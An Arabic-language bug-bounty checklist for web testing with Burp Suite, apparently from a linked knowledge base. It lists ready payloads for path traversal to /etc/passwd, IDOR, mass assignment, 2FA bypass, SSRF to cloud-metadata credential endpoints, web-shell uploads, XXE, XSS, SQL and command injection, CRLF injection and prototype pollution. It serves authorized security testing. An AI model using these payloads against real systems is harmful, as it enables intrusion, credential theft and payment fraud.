# ⚡ قائمة الفحص السريعة الموحدة للصيد المباشر (60-Second Master Checklist)

> **كيف تستخدم هذه القائمة؟**
> افتح هذه الصفحة بجانب نافذة **Burp Suite (Repeater & Proxy)**. كلما اعترضت طلباً لنقطة نهاية، طابق المعاملات مع هذا الجدول ونفذ الفحص فوراً!

---

## 0. البداية السريعة: فحص المتصفح (Firefox) وإعداد Burp Suite ➡️ [[01-reconnaissance/00-hunting-compass-and-approaches|🧭 بوصلة الصائد]] | [[01-reconnaissance/browser-engine-and-url-tricks|🦊 خدعة ..;/ والمتصفح]] | [[01-reconnaissance/single-target-web-recon|🎯 الهدف الفردي]] | [[01-reconnaissance/burp-suite-recon-guide|🛡️ استطلاع Burp]]
*(أول ما تفعله عند فتح أي موقع أو تطبيق ويب جديد)*

- [ ] **فحص المتصفح السريع وكشف المحرك (أول 5 دقائق في Firefox)**:
  - اكشف المحرك عبر **Wappalyzer** وأسماء الكوكيز (`JSESSIONID` = Java، `PHPSESSID` = PHP، `ASP.NET_SessionId` = IIS).
  - اكسر المسار في شريط العنوان بـ `/..;/` و `/%` لإظهار صفحة الخطأ الحقيقية للمحرك الخلفي.
  - **إذا كان Java (Tomcat/Spring)**: جرب `/..;/admin`، `/..;/actuator/env`، `/static/..;/WEB-INF/web.xml`، `/app/..;/..;/..;/etc/passwd`.
  - **إذا كان Nginx**: جرب خدعة غياب الشرطة المائلة: `/static../.env`، `/assets../etc/passwd`.
  - افتح أي صورة أو ملف PDF في تبويب جديد؛ إذا كان الرابط يحتوي على `?file=` أو `?path=`، جرب LFI (`../../../../etc/passwd`) فوراً!
- [ ] **عزل الـ Scope في Burp**:
  - أضف النطاق في **Target > Scope** مع استبعاد مسارات تسجيل الخروج (`.*logout.*`, `.*signout.*`).
  - فعّل خيار **Show only in-scope items** في Proxy HTTP history لإخفاء إعلانات وخدمات الطرف الثالث.
- [ ] **السير الميداني بحسابين (App Walking)**:
  - تصفح كافة ميزات التطبيق (حساب A وحساب B) لتسجيل كل زر ومسار ونموذج في شجرة الموقع.
- [ ] **استرجاع السورس عبر Source Maps (`.js.map`)**:
  - افحص ملفات الـ JS بحثاً عن `//# sourceMappingURL=`.
  - فك الخريطة بـ `unwebpack-sourcemap` أو `unmapjs` لاسترجاع الكود المصدري الأصلي (`.ts`, `.vue`) ومسارات الـ API المخفية.
- [ ] **استخراج الروابط من الأرشيف والزحف الحي**:
  - شغّل: `waymore -i target.com -mode U` و `katana -u https://target.com -jc -depth 3`.
- [ ] **صيد الترويسات والمعاملات المخفية**:
  - في Burp، انقر بالزر الأيمن وشغّل **Param Miner > Guess headers** لاكتشاف ترويسات البروكسي (`X-Forwarded-Host`, `X-Original-URL`).
  - شغّل `x8` أو `arjun` على نقاط النهاية الحساسة لاكتشاف معاملات GET و JSON الخفية.
- [ ] **كشف ثغرات الصلاحيات آلياً (Compare Site Maps)**:
  - استخدم **Engagement tools > Compare site maps** لمقارنة شجرة حساب المسؤول مع حساب المستخدم العادي.

---

## 1. فحص معاملات المعرّفات (Parameters with IDs) ➡️ [[04-authorization-and-access-control/01-idor-and-bola/path-and-numeric-id-tampering|📖 دليل BOLA / IDOR]]
*(عند رؤية `id=`, `user_id=`, `account_id=`, `order=`, `doc=`, `file=`)*

- [ ] **IDOR الأساسي**: استبدل المعرف برقم مستخدم آخر (مستخدم B). هل تظهر بياناته؟
- [ ] **تغيير الـ Verb**: إذا كان `GET /api/user/102` يرجع 403، جرب `POST`, `PUT`, `DELETE`, `PATCH`.
- [ ] **تلويث المعاملات (HPP)**: أرسل المعرف مرتين: `?id=MY_ID&id=VICTIM_ID`.
- [ ] **تحويل الرقم إلى مصفوفة في JSON**: `{"id": [101, 102]}`.
- [ ] **تغيير صيغة الطلب**: من `application/json` إلى `application/xml` أو `multipart/form-data`.
- [ ] **فحص UUID**: هل يمكنك استخراج UUID الضحية من استجابة بحث عام أو منشور بروفايل عام؟

---

## 2. فحص طلبات التسجيل والدخول وتعديل الحساب (Auth & Profiles) ➡️ [[03-authentication-workflow/01-registration/role-parameter-tampering|📖 دليل التسجيل]] | [[03-authentication-workflow/03-two-factor-auth/2fa-response-status-manipulation|📖 دليل 2FA]]

- [ ] **Mass Assignment**: أضف في طلب التسجيل أو تعديل الحساب:
  ```json
  "role": "admin", "is_admin": true, "isAdmin": 1, "plan": "enterprise", "balance": 99999
  ```
- [ ] **تخطي البريد**: أضف `"is_verified": true` أو `"email_verified": true`.
- [ ] **تجاوز قفل الدخول (Brute-Force)**: أضف ترويسات تدوير الـ IP:
  ```http
  X-Forwarded-For: 127.0.0.1
  X-Real-IP: 10.0.0.1
  ```
- [ ] **تجاوز 2FA**: اعترض استجابة الـ OTP وغير `{"success": false}` إلى `{"success": true}` والرد إلى `200 OK`.
- [ ] **تسميم استعادة كلمة السر**: أضف `X-Forwarded-Host: your-collaborator.com` في طلب نسيت كلمة المرور.

---

## 3. فحص العمليات المالية وسلة الشراء (Payments & Checkout) ➡️ [[05-business-logic-and-workflows/01-financial-and-payment-logic/negative-price-and-zero-amount|📖 دليل التلاعب بالسعر]] | [[05-business-logic-and-workflows/04-race-conditions-and-concurrency/single-packet-http2-race|📖 سباق التزامن]]

- [ ] **السعر الصفري والسالب**: جرب إرسال `price: 0.00` أو `price: -100.00`.
- [ ] **الكمية السالبة**: أضف سلعة رئيسية وسلعة أخرى بكمية `-10`.
- [ ] **الفيض الحسابي (Overflow)**: جرب كمية `2147483648`.
- [ ] **تبديل العملة**: غيّر `USD` إلى `JPY` مع إبقاء الرقم ثابتاً.
- [ ] **تخطي خطوات الدفع**: بعد إنشاء السلة، انتقل فوراً لطلب الخطوة الأخيرة `/checkout/confirm` دون دفع.
- [ ] **إعادة استخدام الكوبون**: أرسل طلب تطبيق نفس كود الخصم 5 مرات متتالية.
- [ ] **الصرف المزدوج المتزامن (Race Condition)**: أرسل طلبي صرف رصيد في حزمة شبكية واحدة (Send group in parallel).

---

## 4. فحص المعاملات التي تقبل روابط (URLs & File Fetching) ➡️ [[07-server-side-vulnerabilities/01-ssrf/cloud-metadata-169-254|📖 دليل SSRF وميتاداتا السحابة]]
*(عند رؤية `url=`, `redirect=`, `image_url=`, `webhook=`, `callback=`)*

- [ ] **SSRF إلى ميتاداتا السحابة**:
  - AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  - GCP: `http://metadata.google.internal/computeMetadata/v1/`
  - بدائل Localhost: `http://127.1/`, `http://0.0.0.0/`, `http://2130706433/`
- [ ] **Headless Chrome & PDF SSRF**: إذا كان الموقع يحول HTML إلى PDF (فواتير، بروفايل، تقارير)، احقن `<iframe>` أو `<img>` أو XHR لقراءة الملفات وميتاداتا السحابة:
  ```html
  <iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="800" height="400"></iframe>
  ```
  ➡️ [[07-server-side-vulnerabilities/01-ssrf/pdf-generators-headless-chrome-ssrf|📖 دليل Headless Chrome SSRF]]
- [ ] **Blind SSRF**: ضع نطاق من Burp Collaborator وراقب اتصالات DNS/HTTP.
- [ ] **Open Redirect**: جرب `//evil.com`, `https://target.com@evil.com`.

---

## 5. فحص نماذج رفع الملفات ومعالجة البيانات (File Uploads & XML) ➡️ [[07-server-side-vulnerabilities/03-file-upload-and-traversal/extension-and-mime-bypasses|📖 دليل تجاوز فلاتر رفع الملفات]] | [[07-server-side-vulnerabilities/05-xxe-injection/xxe-injection|📖 دليل XXE Injection]]

- [ ] **رفع شل مباشر**: سمِّ الملف `shell.php` أو `shell.phtml` مع تغيير `Content-Type: image/jpeg`.
- [ ] **الامتدادات المزدوجة والتخطي**: `shell.php.jpg`, `shell.php%00.jpg`, `shell.pHp`.
- [ ] **تخطي المسار في اسم الملف**: سمِّ الملف `../../../../var/www/html/shell.php`.
- [ ] **حقن SVG XSS / XXE**: ارفع ملف `.svg` يحتوي على `<script>alert(1)</script>` أو Entity لقراءة الملفات.
- [ ] **حقن XXE في طلبات XML أو ملفات Office**:
  - استبدل محتوى JSON بـ XML وأرسل:
    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <user><name>&xxe;</name></user>
    ```
  - فك ضغط ملف Excel (`.xlsx`)، احقن Entity داخل `xl/workbook.xml`، ثم أعد الضغط وارفعه. ➡️ [[07-server-side-vulnerabilities/05-xxe-injection/xxe-injection|📖 دليل XXE Injection]]

---

## 6. فحص نصوص الإدخال والبيانات المسلسلة (Input Reflection & Deserialization) ➡️ [[08-client-side-vulnerabilities/01-xss/reflected-xss-methodology|📖 دليل XSS]] | [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/union-and-error-based-sqli|📖 دليل SQL Injection]] | [[07-server-side-vulnerabilities/04-command-injection-and-ssti/insecure-deserialization|📖 دليل Deserialization]]

- [ ] **فحص الرموز الخاصة**: احقن `'"<>&;` وافحص أي الرموز مرت في الكود المصدري بدون تحويل.
- [ ] **حمولات XSS السريعة**:
  - `<svg onload=alert(1)>`
  - `"><img src=x onerror=alert(1)>`
  - `"><script>alert(1)</script>`
- [ ] **حقن SSTI**: احقن `{{7*7}}` أو `${7*7}`. إذا ظهرت `49` فالسيرفر مصاب بحقن قوالب!
- [ ] **حقن أوامر النظام**: احقن `; id` أو `| id` أو `$(id)`.
- [ ] **حقن SQLi**: احقن `'` أو `"` لمشاهدة خطأ السيرفر، أو `' OR sleep(10)-- -` لفحص التأخير الزمني.
- [ ] **إلغاء التسلسل غير الآمن (Insecure Deserialization)**:
  - Java: ابحث عن `rO0AB...` (Base64 لـ `AC ED 00 05`) واستخدم `ysoserial`.
  - PHP: ابحث عن `O:4:"User":...` في الكوكيز أو التوكنات.
  - Python: ابحث عن كائنات Pickle المشفرة بـ Base64. ➡️ [[07-server-side-vulnerabilities/04-command-injection-and-ssti/insecure-deserialization|📖 دليل Deserialization]]

---

## 7. فحص الترويسات وإعدادات البروكسي والنطاقات (Headers, Edge & Subdomains) ➡️ [[02-edge-and-infrastructure/01-reverse-proxy-hop-by-hop-headers|📖 دليل Hop-by-Hop]] | [[02-edge-and-infrastructure/05-subdomain-takeover|📖 دليل Subdomain Takeover]]

- [ ] **Hop-by-Hop Header**: أضف `Connection: close, X-Forwarded-For` للالتفاف على فلاتر WAF.
- [ ] **CORS Misconfiguration**: أضف `Origin: https://evil.com` أو `Origin: null`. هل تعود الاستجابة بـ `Access-Control-Allow-Credentials: true`؟
- [ ] **Web Cache Deception**: أضف `/test.css` إلى نهاية مسار إعدادات الحساب الشخصي. هل يظهر رد `200 OK` مع كاش عام لبياناتك؟
- [ ] **الاستيلاء على النطاقات الفرعية (Subdomain Takeover)**:
  - افحص سجلات CNAME المعلقة التي تشير إلى خدمات ملغاة (S3, GitHub Pages, Heroku, Azure):
    ```bash
    subzy run --targets domains.txt --hide_fails
    ```
  - ➡️ [[02-edge-and-infrastructure/05-subdomain-takeover|📖 دليل Subdomain Takeover]]
- [ ] **حقن CRLF وتسميم الاستجابة (CRLF Injection)**:
  - احقن `%0d%0aSet-Cookie: admin=1` أو `%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>` في معاملات إعادة التوجيه.
  - ➡️ [[02-edge-and-infrastructure/06-crlf-injection|📖 دليل CRLF Injection]]

---

## 8. فحص واجهات البرمجة والويب الحديث (APIs & Modern Web) ➡️ [[06-api-and-modern-web/04-prototype-pollution/prototype-pollution|📖 دليل Prototype Pollution]] | [[06-api-and-modern-web/01-rest-api/mass-assignment-json-injection|📖 دليل Mass Assignment]]

- [ ] **Prototype Pollution (Client-side & Server-side)**:
  - في معاملات JSON: `{"__proto__": {"admin": true, "polluted": "yes"}}`
  - في معاملات URL: `?__proto__[polluted]=true` أو `?constructor[prototype][polluted]=true`
  - افحص في Console المتصفح: `Object.prototype.polluted`.
  - في NodeJS Express/EJS: اختبر الوصول لـ RCE بتلويث `outputFunctionName`.
  - ➡️ [[06-api-and-modern-web/04-prototype-pollution/prototype-pollution|📖 دليل Prototype Pollution]]
- [ ] **GraphQL Introspection**: أرسل `{"query": "{__schema{types{name}}}"}` لاستخراج جميع الأنواع والروابط المخفية.
- [ ] **WebSockets CSWSH**: افحص مصادقة WebSocket handshake بدون ترويسة Origin أو حماية CSRF token.
